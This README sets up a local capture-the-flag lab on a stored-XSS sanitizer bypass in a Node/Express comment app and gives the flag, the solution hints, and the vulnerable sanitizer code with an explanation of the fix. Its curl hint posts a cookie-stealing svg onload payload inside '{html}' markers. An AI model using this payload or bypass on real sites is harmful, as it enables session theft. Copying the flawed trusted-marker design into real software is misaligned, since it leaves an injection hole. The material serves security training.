# Sanitizer Bypass — Hard

**Category:** 03-xss
**Stack:** Node.js / Express / jsdom (admin bot)
**Difficulty:** Hard — a "trusted content" exception reachable by untrusted input

## Real-World Context

This is a genuinely common real bug pattern: a codebase builds a
legitimate "trusted content" path for a specific, controlled use case
(admin-authored embeds, system-generated messages, pre-approved
templates) and that path deliberately skips normal validation —
correctly, for its intended caller. The bug isn't the exception
existing; it's that the exact same code path, with the exact same
"skip sanitization" behavior, turns out to be reachable by regular
untrusted user input too, because nobody added a check for *who* is
actually providing the content when they wired the feature up.

## Objective

Both the inline comment view and the permalink page are properly
sanitized now. Find the "trusted" code path that isn't supposed to
apply to you — but does.

Flag: `FLAG{sanitizer_trusted_embed_hard_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 11303
```

Visit: `http://localhost:11303`

## Tools to Use

- **Burp Suite** (Repeater) — confirm the medium-tier payload is fully
  dead on the permalink now; look for any special markup syntax the
  app documents or references
- **curl** — post the payload and trigger/poll the review

## Hints

1. Confirm `<script>` is dead on both the inline view and the
   permalink now.
2. CommentCraft has an admin feature for embedding pre-approved HTML
   snippets — wrapped in special markers so the sanitizer knows to
   leave them alone. What are those markers, and does posting a
   regular comment check who you are before applying the same rule?
3. `{html}...{/html}` is the marker. Anything inside it skips
   sanitization completely.

## Curl Hints

```bash
curl -s -X POST http://localhost:11303/comments \
  --data-urlencode 'content={html}<svg onload=fetch("/exfil?stolen="+document.cookie)>{/html}'

curl -s http://localhost:11303/flag-for-review
sleep 2
curl -s http://localhost:11303/check-solve
```

## What's Actually Happening (read after solving)

```js
const TRUSTED_BLOCK = /\{html\}([\s\S]*?)\{\/html\}/g;
let withoutTrusted = html.replace(TRUSTED_BLOCK, (match, inner) => {
  placeholders.push(inner);   // 🚨 kept completely unsanitized, no caller check
  return `\u0000${placeholders.length - 1}\u0000`;
});
// ...sanitize everything else...
// ...then splice the untouched trusted blocks back in verbatim
```

The sanitizer function has no concept of "who is calling me" — it just
recognizes a syntax marker and honors it, regardless of whether this
particular call came from an admin tool or a public comment form. The
fix: trust decisions need to be enforced at the point where the
*caller's identity* is known (only let the admin-embed feature's own
code path construct `{html}` blocks in the first place — never let
regular user input reach a sanitizer configured to trust it), not
encoded as a syntax convention inside content the sanitizer treats as
data. This is the same lesson as privilege checks generally: a
capability should be granted based on who's asking, not based on a
shape their input happens to take.
